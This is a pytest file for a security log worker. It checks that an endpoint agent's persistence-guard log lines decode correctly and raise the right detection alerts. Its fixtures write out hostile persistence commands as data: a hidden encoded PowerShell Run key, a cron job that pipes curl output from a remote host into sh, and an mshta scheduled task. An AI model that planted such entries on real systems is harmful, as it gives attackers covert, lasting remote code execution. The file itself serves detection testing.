# tests/worker/test_persistence_guard.py
"""The agent's persistence guard lines (agent/internal/persist Line) decode
with decoders/persistence_guard.yaml and raise one alert per action."""
import asyncio
import glob
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../../worker"))

import pytest  # noqa: E402
import yaml  # noqa: E402

from worker.decoder_engine import DecoderEngine  # noqa: E402
from worker.sigma_engine import SigmaEngine  # noqa: E402

ROOT = os.path.join(os.path.dirname(__file__), "../..")

# As persist.Line formats them (see TestGuardModes, TestLineQuotes,
# TestRegistryRevertAndRestore).
RUN = ('event=persistence_guard action=reverted mechanism=run_key '
       'location="HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\upd" '
       'command="powershell -w hidden -enc SQBFAFgA" reasons="script_host,encoded" target="powershell" '
       'backup=20261214T080000-aabbccdd')
CRON = ('event=persistence_guard action=detected mechanism=cron location="/etc/cron.d/upd" '
        'command="*/5 * * * * root curl -s \\"http://x/a\\" | sh" reasons="download_exec"')
FAILED = ('event=persistence_guard action=failed mechanism=scheduled_task '
          'location="C:\\\\Windows\\\\System32\\\\Tasks\\\\Updater" command="mshta https://x/a.hta" '
          'reasons="script_host,remote" target="mshta" backup=20261214T080000-11223344 '
          'error="schtasks /Change: access denied"')


def _load(pattern):
    return [open(p).read() for p in sorted(glob.glob(os.path.join(ROOT, pattern)))]


@pytest.fixture(scope="module")
def decoders():
    dec = DecoderEngine()
    dec.load_from_yaml_list(sorted(_load("decoders/*.yaml"), key=lambda c: yaml.safe_load(c).get("priority", 100)))
    return dec


@pytest.fixture(scope="module")
def rules():
    sig = SigmaEngine()
    sig.load_from_yaml_list(_load("rules/*.yaml"))
    assert not sig.load_errors, sig.load_errors
    return sig


def _decode(decoders, rules, raw):
    event, name = decoders.decode_named("persistence_guard", raw)
    assert name == "persistence_guard"
    flat = {**event, "log_type": "persistence_guard", "raw_message": raw, "hostname": "h", "group_id": "default"}
    return event, {(m["title"], m["level"]) for m in asyncio.run(rules.evaluate(flat))}


def test_reverted_run_key(decoders, rules):
    event, alerts = _decode(decoders, rules, RUN)
    assert event["persistence.mechanism"] == "run_key"
    assert event["persistence.location"] == "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\upd"
    assert event["process.command_line"] == "powershell -w hidden -enc SQBFAFgA"
    assert event["persistence.reasons"] == "script_host,encoded"
    assert event["persistence.backup"] == "20261214T080000-aabbccdd"
    assert event["event.action"] == "persistence_guard"
    assert alerts == {("Agent Took Out A Suspicious Persistence Entry", "high")}


def test_detected_cron(decoders, rules):
    event, alerts = _decode(decoders, rules, CRON)
    assert event["process.command_line"] == '*/5 * * * * root curl -s "http://x/a" | sh'
    assert alerts == {("Suspicious Persistence Entry On Endpoint", "medium")}


def test_failed_task(decoders, rules):
    event, alerts = _decode(decoders, rules, FAILED)
    assert event["error.message"] == "schtasks /Change: access denied"
    assert alerts == {("Agent Could Not Take Out A Suspicious Persistence Entry", "high")}
